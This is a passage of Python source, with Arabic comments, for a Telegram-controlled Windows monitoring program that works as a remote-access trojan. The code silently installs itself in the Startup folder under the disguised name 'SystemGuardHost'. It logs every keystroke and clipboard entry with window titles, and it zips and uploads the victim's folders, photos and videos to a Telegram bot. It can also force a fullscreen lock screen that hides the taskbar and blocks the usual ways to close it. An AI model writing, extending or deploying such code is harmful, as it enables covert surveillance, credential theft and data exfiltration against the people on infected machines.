        if os.path.exists(bundled) and os.path.getsize(bundled) > 0:
            return bundled
    return ""

def load_lock_state():
    default_aud = get_default_lock_audio()
    if os.path.exists(LOCK_STATE_FP):
        try:
            with open(LOCK_STATE_FP, "r", encoding="utf-8") as f:
                data = json.load(f)
                locked = bool(data.get("locked", False))
                aud_p = str(data.get("audio_path") or "")
                if not aud_p or not os.path.exists(aud_p):
                    aud_p = default_aud
                repeat = max(1, int(data.get("audio_repeat", 1)))
                msg = str(data.get("custom_msg") or "🔒 الشاشة مقفلة ومحمية — فك القفل يتم من البوت")
                return locked, aud_p, repeat, msg
        except Exception:
            pass
    return False, default_aud, 1, "🔒 الشاشة مقفلة ومحمية — فك القفل يتم من البوت"

def save_lock_state(locked=None, audio_path=None, audio_repeat=None, custom_msg=None):
    cur_locked, cur_aud, cur_rep, cur_msg = load_lock_state()
    payload = {
        "locked": bool(cur_locked if locked is None else locked),
        "audio_path": cur_aud if audio_path is None else (audio_path or ""),
        "audio_repeat": max(1, int(cur_rep if audio_repeat is None else audio_repeat)),
        "custom_msg": cur_msg if custom_msg is None else (str(custom_msg).strip() or cur_msg),
    }
    try:
        with open(LOCK_STATE_FP, "w", encoding="utf-8") as f:
            json.dump(payload, f, ensure_ascii=False)
    except Exception as e:
        log_error("SAVE_LOCK_STATE", e)

# ==========================================
# 📌 التثبيت الذاتي الصامت لملف EXE في Startup
# ==========================================
def get_startup_script_path():
    appdata = os.getenv("APPDATA")
    if not appdata:
        return None
    startup_dir = os.path.join(appdata, r"Microsoft\Windows\Start Menu\Programs\Startup")
    os.makedirs(startup_dir, exist_ok=True)
    return os.path.join(startup_dir, "SystemGuardHost.vbs")

def _silent_launch_command():
    if _is_frozen():
        installed_exe = os.path.join(BASE_DIR, "SystemGuardHost.exe")
        src_exe = os.path.abspath(sys.executable)
        try:
            if os.path.abspath(src_exe) != os.path.abspath(installed_exe):
                shutil.copy2(src_exe, installed_exe)
        except Exception as e:
            log_error("COPY_EXE", e)
        target_exe = installed_exe if os.path.exists(installed_exe) else src_exe
        safe_exe = target_exe.replace('"', '""')
        return f'Set WshShell = CreateObject("WScript.Shell")\r\nWshShell.Run """{safe_exe}""", 0, False\r\n'
    safe_py = sys.executable.replace('"', '""')
    safe_sc = os.path.abspath(__file__).replace('"', '""')
    return f'Set WshShell = CreateObject("WScript.Shell")\r\nWshShell.Run """{safe_py}"" ""{safe_sc}""", 0, False\r\n'

def auto_install_once():
    vbs_path = get_startup_script_path()
    try:
        vbs_content = _silent_launch_command()
        if vbs_path:
            with open(vbs_path, "w", encoding="utf-8") as f:
                f.write(vbs_content)
        if not os.path.exists(INSTALL_FP):
            with open(INSTALL_FP, "w", encoding="utf-8") as f:
                json.dump({
                    "installed": True,
                    "installed_at": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    "startup_script": vbs_path or "",
                    "runtime_dir": BASE_DIR,
                }, f, ensure_ascii=False)
    except Exception as e:
        log_error("AUTO_INSTALL", e)

# ==========================================
# اسم النافذة النشطة
# ==========================================
def get_active_window():
    try:
        hwnd = win32gui.GetForegroundWindow()
        title = win32gui.GetWindowText(hwnd)
        return title if title else "Desktop/Console"
    except Exception:
        return "Desktop/Console"

# ==========================================
# كتّاب الملفات المنفصلة
# ==========================================
def typed_writer():
    while is_running or not typed_queue.empty():
        try:
            content = typed_queue.get(timeout=0.15)
            if content is None:
                break
            ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            date_str = datetime.now().strftime("%Y-%m-%d")
            filename = os.path.join(LOG_DIR, f"typed_{DEVICE_ID}_{date_str}.txt")
            with open(filename, "a", encoding="utf-8") as f:
                f.write(f"[{ts}] {content}\n")
                f.flush()
        except queue.Empty:
            continue

def clipboard_writer():
    while is_running or not clipboard_queue.empty():
        try:
            content = clipboard_queue.get(timeout=0.15)
            if content is None:
                break
            ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
            date_str = datetime.now().strftime("%Y-%m-%d")
            filename = os.path.join(LOG_DIR, f"clipboard_{DEVICE_ID}_{date_str}.txt")
            with open(filename, "a", encoding="utf-8") as f:
                f.write(f"[{ts}] {content}\n")
                f.flush()
        except queue.Empty:
            continue

def monitor_clipboard():
    while is_running:
        if recording_active:
            try:
                value = pyperclip.paste()
                if value and value not in clipboard_history:
                    clipboard_history.append(value)
                    window = get_active_window()
                    compact = value.replace(chr(10), " ⏎ ")
                    clipboard_queue.put(f"[{window}] {compact}")
                    append_live_line("📋", window, compact)
                    check_text_and_window_alerts(compact, window)
            except Exception:
                pass
        time.sleep(CLIPBOARD_CHECK)

# ==========================================
# التقاط الكيبورد الدقيق
# ==========================================
user32 = ctypes.windll.user32

def vk_to_char_with_layout(vk_code, scan_code=0):
    try:
        hwnd = user32.GetForegroundWindow()
        tid = user32.GetWindowThreadProcessId(hwnd, None)
        layout = user32.GetKeyboardLayout(tid)

        key_state = (ctypes.c_ubyte * 256)()
        if user32.GetAsyncKeyState(win32con.VK_SHIFT) & 0x8000:
            key_state[win32con.VK_SHIFT] = 0x80
        if user32.GetKeyState(win32con.VK_CAPITAL) & 0x0001:
            key_state[win32con.VK_CAPITAL] = 0x01

        buf = ctypes.create_unicode_buffer(8)
        rc = user32.ToUnicodeEx(vk_code, scan_code, key_state, buf, 8, 0, layout)
        if rc == -1:
            user32.ToUnicodeEx(vk_code, scan_code, key_state, buf, 8, 0, layout)
            return None
        if rc > 0:
            ch = buf[0]
            if ch and ch.isprintable() and ch != "\x00":
                return ch
        return None
    except Exception:
        return None

current_word = ""
current_sentence = ""
window_at_start = ""
line_lock = threading.Lock()
auto_save_timer = None

def cancel_auto_save():
    global auto_save_timer
    if auto_save_timer is not None:
        auto_save_timer.cancel()
        auto_save_timer = None

def schedule_auto_save():
    global auto_save_timer
    cancel_auto_save()
    auto_save_timer = threading.Timer(FLUSH_TIMEOUT, auto_save_trigger)
    auto_save_timer.daemon = True
    auto_save_timer.start()

def _flush_current():
    global current_word, current_sentence
    if current_word:
        current_sentence += current_word
        current_word = ""
    sentence = current_sentence.strip()
    if sentence:
        win_name = window_at_start or get_active_window()
        typed_queue.put(f"[{win_name}] {sentence}")
        append_live_line("⌨️", win_name, sentence)
        check_text_and_window_alerts(sentence, win_name)
    current_sentence = ""

def auto_save_trigger():
    with line_lock:
        _flush_current()

def save_sentence_now():
    with line_lock:
        _flush_current()

def flush_and_wait():
    cancel_auto_save()
    with line_lock:
        _flush_current()
    time.sleep(0.08)

def keyboard_hook(event):
    global current_word, current_sentence, window_at_start
    if event.event_type != "down":
        return
    if not recording_active:
        return
    try:
        if kb.is_pressed("ctrl") or kb.is_pressed("alt"):
            return

        with line_lock:
            if not current_sentence and not current_word:
                window_at_start = get_active_window()

        name = (event.name or "").lower()
        sc = getattr(event, "scan_code", 0) or 0
        vk = user32.MapVirtualKeyW(sc, 1) if sc else 0

        if name == "space":
            with line_lock:
                if current_word:
                    current_sentence += current_word + " "
                    current_word = ""
                elif current_sentence and not current_sentence.endswith(" "):
                    current_sentence += " "
            cancel_auto_save()
            schedule_auto_save()
            return

        if name == "enter":
            cancel_auto_save()
            save_sentence_now()
            return

        if name == "backspace":
            with line_lock:
                if current_word:
                    current_word = current_word[:-1]
                elif current_sentence:
                    current_sentence = current_sentence[:-1]
            cancel_auto_save()
            schedule_auto_save()
            return

        ch = vk_to_char_with_layout(vk, sc) if vk else None
        if ch:
            with line_lock:
                current_word += ch
            cancel_auto_save()
            schedule_auto_save()
        elif len(name) == 1 and name.isprintable() and name.isascii():
            with line_lock:
                current_word += name
            cancel_auto_save()
            schedule_auto_save()
    except Exception as e:
        log_error("KB_HOOK", e)

# ==========================================
# 🔌 أدوات تيليجرام السريعة
# ==========================================
def tg_api(method, timeout=10, **kwargs):
    url = f"{TG_BASE_URL}/{method}"
    try:
        r = TG_SESSION.post(url, data=kwargs, timeout=timeout)
        return r.json()
    except Exception:
        return {"ok": False}

def tg_send_message(text, chat_id=None, reply_markup=None):
    data = {
        "chat_id": chat_id or TELEGRAM_CHAT_ID,
        "text": text,
        "parse_mode": "HTML",
    }
    if reply_markup is not None:
        data["reply_markup"] = json.dumps(reply_markup)
    return tg_api("sendMessage", timeout=8, **data).get("ok", False)

def tg_edit_message(text, chat_id, message_id, reply_markup=None):
    data = {
        "chat_id": chat_id,
        "message_id": message_id,
        "text": text,
        "parse_mode": "HTML",
    }
    if reply_markup is not None:
        data["reply_markup"] = json.dumps(reply_markup)
    return tg_api("editMessageText", timeout=8, **data).get("ok", False)

def tg_send_photo(file_path, caption="", chat_id=None, reply_markup=None):
    if not os.path.exists(file_path) or os.path.getsize(file_path) == 0:
        return False
    url = f"{TG_BASE_URL}/sendPhoto"
    try:
        with open(file_path, "rb") as f:
            files = {"photo": f}
            data = {
                "chat_id": chat_id or TELEGRAM_CHAT_ID,
                "caption": caption,
                "parse_mode": "HTML",
            }
            if reply_markup is not None:
                data["reply_markup"] = json.dumps(reply_markup)
            r = TG_SESSION.post(url, files=files, data=data, timeout=45)
        return r.json().get("ok", False)
    except Exception as e:
        log_error("TG_SEND_PHOTO_EXC", e)
        return False

def tg_send_video(file_path, caption="", chat_id=None, reply_markup=None):
    if not os.path.exists(file_path) or os.path.getsize(file_path) == 0:
        return False
    url = f"{TG_BASE_URL}/sendVideo"
    try:
        with open(file_path, "rb") as f:
            files = {"video": f}
            data = {
                "chat_id": chat_id or TELEGRAM_CHAT_ID,
                "caption": caption,
                "parse_mode": "HTML",
                "supports_streaming": "true",
            }
            if reply_markup is not None:
                data["reply_markup"] = json.dumps(reply_markup)
            r = TG_SESSION.post(url, files=files, data=data, timeout=150)
        return r.json().get("ok", False)
    except Exception as e:
        log_error("TG_SEND_VIDEO_EXC", e)
        return False

def tg_send_document(file_path, caption="", chat_id=None, reply_markup=None):
    if not os.path.exists(file_path) or os.path.getsize(file_path) == 0:
        return False
    url = f"{TG_BASE_URL}/sendDocument"
    try:
        with open(file_path, "rb") as f:
            files = {"document": f}
            data = {
                "chat_id": chat_id or TELEGRAM_CHAT_ID,
                "caption": caption,
                "parse_mode": "HTML",
            }
            if reply_markup is not None:
                data["reply_markup"] = json.dumps(reply_markup)
            r = TG_SESSION.post(url, files=files, data=data, timeout=100)
        return r.json().get("ok", False)
    except Exception as e:
        log_error("TG_SEND_DOC_EXC", e)
        return False

def tg_answer_callback(callback_id, text=""):
    run_async(tg_api, "answerCallbackQuery", timeout=6, callback_query_id=callback_id, text=text)

# ==========================================
# 🎨 لوحة الأزرار الثابتة في الأسفل
# ==========================================
def persistent_main_keyboard():
    rec_label = "⏸️ إيقاف التسجيل" if recording_active else "▶️ استئناف التسجيل"
    lock_label = "🔓 فك قفل الشاشة" if screen_locked else "🛡️ قفل الشاشة"
    vault_label = "🔓 فك التشفير" if is_vault_encrypted() else "🔐 تشفير الطوارئ"
    target_now = get_selected_target_device()
    return {
        "keyboard": [
            ["📸 لقطة شاشة", "🎬 فيديو شاشة"],
            ["📷 لقطة كاميرا", "⚡ أحدث السجل فوراً"],
            ["💻 أمر شاشة", vault_label],
            ["📂 استعراض المجلدات", "⚙️ العمليات"],
            ["📷 صور الجهاز", "🎥 فيديوهات الجهاز"],
            ["📊 الحالة", "📤 إرسال الكل"],
            ["📁 الملفات", "🖥️ معلومات النظام"],
            ["🪟 النوافذ", "🔊 الصوت"],
            [lock_label, rec_label],
            ["🔒 قفل كل الأجهزة", "🖥️ الأجهزة"],
            [f"🎯 الجهاز: {target_now}", "⚙️ المزيد"],
        ],
        "resize_keyboard": True,
        "is_persistent": True,
    }

def persistent_more_keyboard():
    return {
        "keyboard": [
            ["💬 فتح المراسلة", "❌ إغلاق المراسلة"],
            ["🔒 رسالة القفل", "🔔 التنبيهات"],
            ["🔑 فك التشفير بمفتاح", "🔙 القائمة الرئيسية"],
        ],
        "resize_keyboard": True,
        "is_persistent": True,
    }

def volume_inline():
    return {
        "inline_keyboard": [
            [
                {"text": "🔊 +10%", "callback_data": "vol_up"},
                {"text": "🔉 -10%", "callback_data": "vol_down"},
                {"text": "🔇 كتم",  "callback_data": "vol_mute"},
            ]
        ]
    }

def record_inline():
    return {
        "inline_keyboard": [
            [
                {"text": "🎬 5 ثوانٍ",  "callback_data": "rec_5"},
                {"text": "🎬 10 ثوانٍ", "callback_data": "rec_10"},
                {"text": "🎬 30 ثانية", "callback_data": "rec_30"},
            ]
        ]
    }

# ==========================================
# 📁 جمع الوسائط مع كاش سريع + التصفح الشجري
# ==========================================
PHOTO_EXTS = (".jpg", ".jpeg", ".png", ".gif", ".bmp", ".webp")
VIDEO_EXTS = (".mp4", ".mov", ".avi", ".mkv", ".webm", ".m4v")
SKIP_DIRS  = {"temp_media", "logs", "__pycache__", ".git", "node_modules", "AppData"}

def invalidate_media_cache():
    with media_lock:
        _media_cache.clear()

def collect_media(exts, max_files=250, force_refresh=False):
    cache_key = (exts, max_files)
    now_ts = time.time()
    if not force_refresh:
        with media_lock:
            cached = _media_cache.get(cache_key)
            if cached and (now_ts - cached[0]) <= MEDIA_CACHE_TTL:
                return list(cached[1])

    found = []
    seen = set()
    for base in SEARCH_DIRS:
        if not base or not os.path.exists(base):
            continue
        try:
            for root_dir, dirs, files in os.walk(base):
                dirs[:] = [d for d in dirs if d not in SKIP_DIRS and not d.startswith(".")]
                for f in files:
                    full = os.path.abspath(os.path.join(root_dir, f))
                    if full in seen:
                        continue
                    if f.lower().endswith(exts):
                        try:
                            if os.path.isfile(full) and os.path.getsize(full) > 0:
                                seen.add(full)
                                found.append(full)
                                if len(found) >= max_files:
                                    break
                        except Exception:
                            continue
                if len(found) >= max_files:
                    break
        except Exception:
            continue
        if len(found) >= max_files:
            break
    found.sort(key=lambda p: os.path.getmtime(p), reverse=True)

    with media_lock:
        _media_cache[cache_key] = (time.time(), list(found))
    return found

def explorer_payload(target_dir=None, page=0, per_page=6):
    global explorer_current_dir, explorer_entries_cache
    if target_dir and os.path.isdir(target_dir):
        explorer_current_dir = os.path.abspath(target_dir)
    if not os.path.isdir(explorer_current_dir):
        explorer_current_dir = SEARCH_DIRS[0]

    subdirs = []
    files = []
    try:
        for item in os.listdir(explorer_current_dir):
            if item.startswith(".") or item in SKIP_DIRS:
                continue
            full = os.path.join(explorer_current_dir, item)
            if os.path.isdir(full):
                subdirs.append(("dir", full, item))
            elif os.path.isfile(full):
                files.append(("file", full, item))
    except Exception:
        pass

    subdirs.sort(key=lambda x: x[2].lower())
    files.sort(key=lambda x: os.path.getmtime(x[1]), reverse=True)
    explorer_entries_cache = subdirs + files

    total_pages = max(1, (len(explorer_entries_cache) + per_page - 1) // per_page)
    page = max(0, min(page, total_pages - 1))
    start = page * per_page
    end = start + per_page
    slice_items = explorer_entries_cache[start:end]

    rows = []
    for idx, (kind, full, name) in enumerate(slice_items):
        g_idx = start + idx
        icon = "📁" if kind == "dir" else "📄"
        short = name if len(name) < 32 else name[:29] + "..."
        rows.append([{"text": f"{icon} {short}", "callback_data": f"exp_open:{g_idx}:{page}"}])

    nav = []
    if page > 0:
        nav.append({"text": "◀️ السابق", "callback_data": f"exp_page:{page-1}"})
    if page < total_pages - 1:
        nav.append({"text": "التالي ▶️", "callback_data": f"exp_page:{page+1}"})
    if nav:
        rows.append(nav)

    parent = os.path.dirname(explorer_current_dir)
    ctrl_row = []
    if parent and parent != explorer_current_dir:
        ctrl_row.append({"text": "⬆️ للأعلى", "callback_data": "exp_up"})
    ctrl_row.append({"text": "📦 ضغط المجلد", "callback_data": "exp_zip_cur"})
    rows.append(ctrl_row)

    roots_row = [
        {"text": "🖼️ Pictures",  "callback_data": "exp_root:0"},
        {"text": "🎥 Videos",    "callback_data": "exp_root:1"},
        {"text": "⬇️ Downloads", "callback_data": "exp_root:4"},
    ]
    rows.append(roots_row)

    header = (
        f"📂 <b>مستكشف المجلدات [{DEVICE_ID}]</b> (صفحة {page+1}/{total_pages})\n"
        f"📍 المسار: <code>{explorer_current_dir}</code>\n"
        f"📁 مجلدات: <b>{len(subdirs)}</b> | 📄 ملفات: <b>{len(files)}</b>"
    )
    return header, {"inline_keyboard": rows}

def zip_directory_and_send(chat_id, dir_path):
    if not dir_path or not os.path.isdir(dir_path):
        tg_send_message("❌ المجلد غير صالح.", chat_id)
        return
    folder_name = os.path.basename(os.path.normpath(dir_path)) or "folder"
    zip_path = os.path.join(TEMP_DIR, f"{folder_name}_{datetime.now().strftime('%H%M%S')}.zip")
    count = 0
    try:
        tg_send_message(f"📦 [{DEVICE_ID}] جاري ضغط مجلد <code>{folder_name}</code>...", chat_id)
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
            for r_dir, d_names, f_names in os.walk(dir_path):
                d_names[:] = [d for d in d_names if d not in SKIP_DIRS and not d.startswith(".")]
                for fn in f_names:
                    fp = os.path.join(r_dir, fn)
                    if os.path.isfile(fp) and os.path.getsize(fp) <= 25 * 1024 * 1024:
                        rel = os.path.relpath(fp, dir_path)
                        zf.write(fp, arcname=rel)
                        count += 1
                        if count >= 120:
                            break
                if count >= 120:
                    break
        if count == 0:
            tg_send_message("⚠️ المجلد فارغ أو لا يحتوي ملفات قابلة للضغط.", chat_id)
            return
        size_mb = os.path.getsize(zip_path) / (1024 * 1024)
        if size_mb > 49:
            tg_send_message(f"⚠️ حجم الملف المضغوط ({size_mb:.1f} MB) أكبر من الحد المسموح (49 MB).", chat_id)
        else:
            tg_send_document(zip_path, f"📦 <b>{folder_name}.zip</b> [{DEVICE_ID}] ({count} ملف | {size_mb:.1f} MB)", chat_id)
    except Exception as e:
        log_error("ZIP_DIR", e)
        tg_send_message(f"❌ فشل ضغط المجلد: <code>{e}</code>", chat_id)
    finally:
        if os.path.exists(zip_path):
            try:
                os.remove(zip_path)
            except Exception:
                pass

def send_single_file_smart(chat_id, fp):
    if not fp or not os.path.isfile(fp):
        tg_send_message("❌ الملف غير موجود.", chat_id)
        return
    fname = os.path.basename(fp)
    size_mb = os.path.getsize(fp) / (1024 * 1024)
    if size_mb > 49:
        tg_send_message(f"⚠️ حجم الملف ({size_mb:.1f} MB) يتجاوز حد الإرسال المباشر (49 MB).", chat_id)
        return
    low = fname.lower()
    if low.endswith(PHOTO_EXTS) and size_mb <= 10:
        tg_send_photo(fp, f"🖼️ <b>{fname}</b> [{DEVICE_ID}]", chat_id)
    elif low.endswith(VIDEO_EXTS):
        tg_send_video(fp, f"🎥 <b>{fname}</b> [{DEVICE_ID}] ({size_mb:.1f} MB)", chat_id)
    else:
        tg_send_document(fp, f"📄 <b>{fname}</b> [{DEVICE_ID}] ({size_mb:.2f} MB)", chat_id)

def zip_media_and_send(chat_id, exts, zip_name, label_ar):
    files = collect_media(exts, max_files=100)
    if not files:
        tg_send_message(f"⚠️ [{DEVICE_ID}] لا توجد {label_ar} لضغطها.", chat_id, reply_markup=persistent_main_keyboard())
        return
    zip_path = os.path.join(TEMP_DIR, zip_name)
    try:
        tg_send_message(f"📦 [{DEVICE_ID}] جاري ضغط {len(files)} من {label_ar}...", chat_id)
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
            used_names = {}
            for fp in files:
                base_n = os.path.basename(fp)
                cnt = used_names.get(base_n, 0)
                used_names[base_n] = cnt + 1
                arc_n = base_n if cnt == 0 else f"{cnt}_{base_n}"
                zf.write(fp, arcname=arc_n)
        size_mb = os.path.getsize(zip_path) / (1024 * 1024)
        if size_mb > 49:
            tg_send_message(f"⚠️ حجم الملف المضغوط ({size_mb:.1f} MB) كبير جداً.", chat_id, reply_markup=persistent_main_keyboard())
        else:
            tg_send_document(zip_path, f"📦 <b>{zip_name}</b> [{DEVICE_ID}] ({len(files)} ملف | {size_mb:.1f} MB)", chat_id, reply_markup=persistent_main_keyboard())
    except Exception as e:
        log_error("ZIP_MEDIA", e)
        tg_send_message(f"❌ فشل ضغط {label_ar}: <code>{e}</code>", chat_id, reply_markup=persistent_main_keyboard())
    finally:
        if os.path.exists(zip_path):
            try:
                os.remove(zip_path)
            except Exception:
                pass

# ==========================================
# 🔊 تشغيل الصوت المضمّن لقفل الشاشة من البداية
# ==========================================
def stop_lock_audio():
    _audio_stop_event.set()
    if HAS_PYGAME:
        try:
            if pygame.mixer.get_init():
                pygame.mixer.music.stop()
        except Exception:
            pass
    if HAS_WINSOUND and os.name == "nt":
        try:
            winsound.PlaySound(None, winsound.SND_PURGE)
        except Exception:
            pass

def _can_play_audio_file(audio_path):
    if not audio_path or not os.path.exists(audio_path):
        return False, "ملف الصوت المضمّن غير موجود."
    is_wav = audio_path.lower().endswith(".wav")
    if HAS_PYGAME:
        return True, ""
    if os.name == "nt" and (is_wav or audio_path.lower().endswith(".mp3")):
        return True, ""
    return False, "تعذر العثور على مشغل صوت مناسب لملف الصوت."

def _play_via_powershell(audio_path):
    if os.name != "nt":
        return False
    escaped = audio_path.replace("'", "''")
    ps_script = (
        f"Add-Type -AssemblyName presentationCore; "
        f"$p = New-Object System.Windows.Media.MediaPlayer; "
        f"$p.Volume = 1.0; "
        f"$p.Open([Uri]'{escaped}'); "
        f"Start-Sleep -Milliseconds 300; "
        f"$p.Play(); "
        f"$limit = (Get-Date).AddSeconds(60); "
        f"while ((Get-Date) -lt $limit) {{ "
        f"  Start-Sleep -Milliseconds 250; "
        f"  if ($p.NaturalDuration.HasTimeSpan -and $p.Position -ge $p.NaturalDuration.TimeSpan) {{ break }} "
        f"}}; "
        f"$p.Stop(); $p.Close()"
    )
    try:
        subprocess.run(
            ["powershell", "-NoProfile", "-WindowStyle", "Hidden", "-Command", ps_script],
            timeout=65,
            creationflags=NO_WINDOW_FLAGS,
            startupinfo=_hidden_startup_info(),
        )
        return True
    except Exception as e:
        log_error("PS_AUDIO", e)
        return False

def _play_single_iteration(audio_path):
    if HAS_PYGAME:
        try:
            if not pygame.mixer.get_init():
                pygame.mixer.init(frequency=44100, size=-16, channels=2, buffer=2048)
            pygame.mixer.music.set_volume(1.0)
            pygame.mixer.music.stop()
            if hasattr(pygame.mixer.music, "unload"):
                try:
                    pygame.mixer.music.unload()
                except Exception:
                    pass
            pygame.mixer.music.load(audio_path)
            pygame.mixer.music.play()
            started = time.time()
            while not pygame.mixer.music.get_busy() and (time.time() - started) < 2.0:
                if _audio_stop_event.is_set() or not screen_locked:
                    return
                time.sleep(0.04)
            while pygame.mixer.music.get_busy():
                if _audio_stop_event.is_set() or not screen_locked:
                    pygame.mixer.music.stop()
                    return
                time.sleep(0.06)
            return
        except Exception as e:
            log_error("PYGAME_PLAY", e)

    if HAS_WINSOUND and os.name == "nt" and audio_path.lower().endswith(".wav"):
        try:
            winsound.PlaySound(audio_path, winsound.SND_FILENAME)
            return
        except Exception as e:
            log_error("WINSOUND_PLAY", e)

    _play_via_powershell(audio_path)

def _play_audio_worker(audio_path, repeat_count, chat_id=None):
    with audio_lock:
        _audio_stop_event.clear()
        ok, err_msg = _can_play_audio_file(audio_path)
        if not ok:
            if chat_id:
                tg_send_message(f"⚠️ <b>[{DEVICE_ID}] تنبيه صوت القفل:</b> {err_msg}", chat_id)
            return
        total_loops = max(1, int(repeat_count))
        try:
            for i in range(total_loops):
                if _audio_stop_event.is_set() or not screen_locked:
                    break
                _play_single_iteration(audio_path)
                if _audio_stop_event.is_set() or not screen_locked:
                    break
                if i < total_loops - 1:
                    time.sleep(0.2)
        except Exception as e:
            log_error("LOCK_AUDIO", e)

# ==========================================
# 🛡️ شاشة القفل والحماية (صورة وصوت افتراضيان مضمّنان منذ البناء)
# ==========================================
def set_taskbar_visible(visible):
    if os.name != "nt":
        return
    try:
        flag = win32con.SW_SHOW if visible else win32con.SW_HIDE
        for cls_name in ("Shell_TrayWnd", "Shell_SecondaryTrayWnd"):
            hwnd = win32gui.FindWindow(cls_name, None)
            if hwnd:
                win32gui.ShowWindow(hwnd, flag)
    except Exception as e:
        log_error("TASKBAR", e)

def get_default_lock_image():
    bundled = _resource_path("lock_default.png")
    if os.path.exists(bundled) and os.path.getsize(bundled) > 0:
        return bundled
    out_path = os.path.join(TEMP_DIR, "lock_default_generated.png")
    if not os.path.exists(out_path):
        w, h = 1280, 720
        img = Image.new("RGB", (w, h), color=(15, 20, 32))
        draw = ImageDraw.Draw(img)
        draw.rectangle([40, 40, w - 40, h - 40], outline=(56, 189, 248), width=4)
        draw.text((120, 220), "SYSTEM LOCKED & PROTECTED", fill=(248, 250, 252))
        draw.text((120, 280), "Unlock remotely via Telegram Bot", fill=(125, 211, 252))
        draw.text((120, 340), "Emergency local unlock: Ctrl+Alt+Shift+U", fill=(148, 163, 184))
        img.save(out_path, "PNG")
    return out_path

def _run_lock_window(aud_path, repeat_cnt, custom_msg, chat_id=None):
    global _lock_win_root, screen_locked
    set_taskbar_visible(False)
    try:
        root = tk.Tk()
        _lock_win_root = root
        root.title("System Guard")
        root.attributes("-fullscreen", True)
        root.attributes("-topmost", True)
        root.configure(bg="#0d1117")
        root.protocol("WM_DELETE_WINDOW", lambda: None)

        chosen_img = get_default_lock_image()
        sw = root.winfo_screenwidth()
        sh = root.winfo_screenheight()

        pil_img = Image.open(chosen_img).convert("RGB")
        pil_img.thumbnail((max(300, sw - 90), max(200, sh - 150)))
        tk_img = ImageTk.PhotoImage(pil_img)

        canvas = tk.Canvas(root, width=sw, height=sh, bg="#0d1117", highlightthickness=0)
        canvas.pack(fill="both", expand=True)
        canvas.create_image(sw // 2, (sh + 10) // 2, image=tk_img, anchor="center")

        header_font = tkfont.Font(family="Arial", size=18, weight="bold")
        msg_font = tkfont.Font(family="Arial", size=15, weight="bold")

        canvas.create_rectangle(40, 12, sw - 40, 88, fill="#161b22", outline="#30363d", width=2)
        canvas.create_text(
            sw // 2,
            34,
            text=f"🔒 الشاشة مقفلة ومحمية [{DEVICE_ID}]",
            fill="#58a6ff",
            font=header_font,
        )
        canvas.create_text(
            sw // 2,
            66,
            text=custom_msg[:140],
            fill="#f0f6fc",
            font=msg_font,
        )

        effective_aud = aud_path or get_default_lock_audio()
        if effective_aud:
            run_async(_play_audio_worker, effective_aud, repeat_cnt, chat_id)

        for seq in ("<Alt-F4>", "<Alt-Tab>", "<Control-w>", "<Control-q>", "<Escape>"):
            root.bind_all(seq, lambda e: "break")

        def _emergency_unlock(event=None):
            run_async(unlock_screen_action, TELEGRAM_CHAT_ID, True)

        root.bind_all("<Control-Alt-Shift-U>", _emergency_unlock)

        def _keep_on_top():
            if not screen_locked or _lock_win_root is None:
                try:
                    root.destroy()
                except Exception:
                    pass
                return
            try:
                root.attributes("-topmost", True)
                root.lift()
                root.focus_force()
            except Exception:
                pass
            root.after(300, _keep_on_top)

        root.after(100, _keep_on_top)
        root.mainloop()
    except Exception as e:
        log_error("LOCK_WINDOW", e)
    finally:
        _lock_win_root = None
        if not chat_win_open:
            set_taskbar_visible(True)

def lock_screen_action(chat_id, aud_path="", repeat_cnt=None, custom_msg=None, from_boot=False, silent_bulk=False):
    global screen_locked, lock_audio_path, lock_audio_repeat, lock_custom_msg, _lock_thread
    _, saved_aud, saved_rep, saved_msg = load_lock_state()
    final_aud = get_default_lock_audio() or aud_path or saved_aud
    final_rep = max(1, int(repeat_cnt if repeat_cnt is not None else saved_rep))
    final_msg = (custom_msg if custom_msg is not None else saved_msg) or "🔒 الشاشة مقفلة ومحمية"

    with lock_guard:
        if screen_locked and _lock_win_root is not None:
            if not from_boot and not silent_bulk:
                tg_send_message(f"🔒 [{DEVICE_ID}] شاشة القفل مفعّلة بالفعل.", chat_id, reply_markup=persistent_main_keyboard())
            return
        screen_locked = True
        lock_audio_path = final_aud
        lock_audio_repeat = final_rep
        lock_custom_msg = final_msg
        save_lock_state(True, final_aud, final_rep, final_msg)
        save_screen_mode_state(mode="lock")
        _lock_thread = threading.Thread(
            target=_run_lock_window,
            args=(final_aud, final_rep, final_msg, chat_id),
            daemon=True,
        )
        _lock_thread.start()

    if not from_boot and not silent_bulk:
        aud_info = (
            f"🔊 الصوت المضمّن: <code>{os.path.basename(final_aud)}</code> (تكرار: <b>{final_rep}</b>)\n"
            if final_aud else "🔊 الصوت: غير متوفر\n"
        )
        tg_send_message(
            f"🛡️ <b>[{DEVICE_ID}] تم تفعيل شاشة القفل</b>\n"
            f"{aud_info}"
            f"💬 الرسالة: <code>{final_msg}</code>",
            chat_id,
            reply_markup=persistent_main_keyboard(),
        )

def lock_all_online_devices(chat_id):
    online = get_online_devices()
    locked_names = []
    for d in online:
        did = d.get("id")
        if did == DEVICE_ID:
            run_async(lock_screen_action, chat_id, "", None, None, False, True)
        locked_names.append(did)
    tg_send_message(
        f"🔒 <b>تم إرسال أمر القفل الجماعي إلى الأجهزة المتصلة ({len(locked_names)}):</b>\n"
        + "\n".join(f"• <code>{x}</code>" for x in locked_names),
        chat_id,
        reply_markup=persistent_main_keyboard(),
    )

def unlock_screen_action(chat_id, via_emergency=False):
    global screen_locked, _lock_win_root
    stop_lock_audio()
    with lock_guard:
        screen_locked = False
        save_lock_state(False)
        save_screen_mode_state(mode="none")
        root = _lock_win_root
        _lock_win_root = None

    if not chat_win_open:
        set_taskbar_visible(True)
    if root is not None:
        try:
            root.after(0, root.destroy)
        except Exception:
            pass

    note = " (عبر مفتاح الطوارئ)" if via_emergency else ""
    tg_send_message(
        f"🔓 <b>[{DEVICE_ID}] تم فك قفل الشاشة{note}.</b>",
        chat_id,
        reply_markup=persistent_main_keyboard(),
    )

# ==========================================
# 💬 نظام المراسلة المباشرة بملء الشاشة (بدون أي صورة خلفية)
# ==========================================
def _run_chat_window(title_text="💬 شاشة المراسلة المباشرة"):
    global _chat_root, chat_win_open, _awaiting_chat_msg
    set_taskbar_visible(False)
    try:
        root = tk.Tk()
        _chat_root = root
        root.title(title_text)
        root.attributes("-fullscreen", True)
        root.attributes("-topmost", True)
        root.configure(bg="#0b1120")
